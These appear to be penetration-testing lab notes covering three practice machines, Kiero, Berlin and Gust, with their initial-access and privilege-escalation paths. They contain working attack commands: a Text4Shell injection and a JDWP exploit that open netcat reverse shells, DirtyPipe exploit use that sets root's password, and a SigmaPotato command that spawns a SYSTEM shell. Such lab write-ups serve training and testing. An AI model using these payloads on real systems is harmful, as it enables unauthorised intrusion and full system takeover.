Here are concise notes for the three machines:

---

## Kiero (192.168.162.149) — Linux

**Ports:** 21, 22, 80, 161/udp

**Initial Access**

- Hydra SNMP → community string `public`
- `snmpwalk -v2c -c public <IP> NET-SNMP-EXTEND-MIB::nsExtendObjects` → reveals RESET script resets `kiero` to default password
- FTP login `kiero:kiero` → grab `id_rsa`
- `ssh john@<IP> -i id_rsa` → shell as john

**PrivEsc — DirtyPipe (CVE-2022-0847)**

- linpeas → kernel vulnerable
- Clone: `https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits`
- `chmod 777 compile.sh && ./compile.sh && ./exploit-1`
- Sets root password to `piped` → drops root shell

---

## Berlin (192.168.162.150) — Linux

**Ports:** 22, 8080

**Initial Access — Text4Shell (CVE-2022-42889)**

- gobuster → `/CHANGELOG` reveals Apache Commons Text 1.8
- Exploit via search endpoint:

```bash
curl 'http://<IP>:8080/search?query=${script:javascript:java.lang.Runtime.getRuntime().exec('busybox nc <LHOST> 4444 -e sh')}'
```

- Catch shell with `rlwrap nc -nlvp 4444` → shell as `dev`

**PrivEsc — JDWP (EDB-46501)**

- linpeas → root running `java -Xdebug -Xrunjdwp:transport=dt_socket,address=8000,server=y`
- SSH reverse port forward to expose port 8000 to Kali:

```bash
ssh -f -N -R 8000:localhost:8000 kali@<LHOST>
```

- Run exploit: `python2 46501.py -t 127.0.0.1 -p 8000 --cmd 'busybox nc <LHOST> 9999 -e sh'`
- Trigger event: `nc 127.0.0.1 5000` (from victim)
- Catch root shell on `rlwrap nc -nlvp 9999`

---

## Gust (192.168.162.151) — Windows

**Ports:** 80, 3389, 8021

**Initial Access — FreeSWITCH RCE (EDB-47799)**

- Port 8021 → FreeSWITCH 1.10.1
- Verify RCE: `python 47799.py <IP> whoami`
- Send powershell base64 reverse shell payload via exploit
- Catch shell on `rlwrap nc -nlvp 4444` → shell as `chris`

**PrivEsc — SeImpersonatePrivilege → SigmaPotato**

- `whoami /priv` → `SeImpersonatePrivilege` enabled
- `.\SigmaPotato.exe 'nc64.exe <LHOST> 9999 -e cmd.exe'`
- Catch SYSTEM shell on `rlwrap nc -nlvp 9999`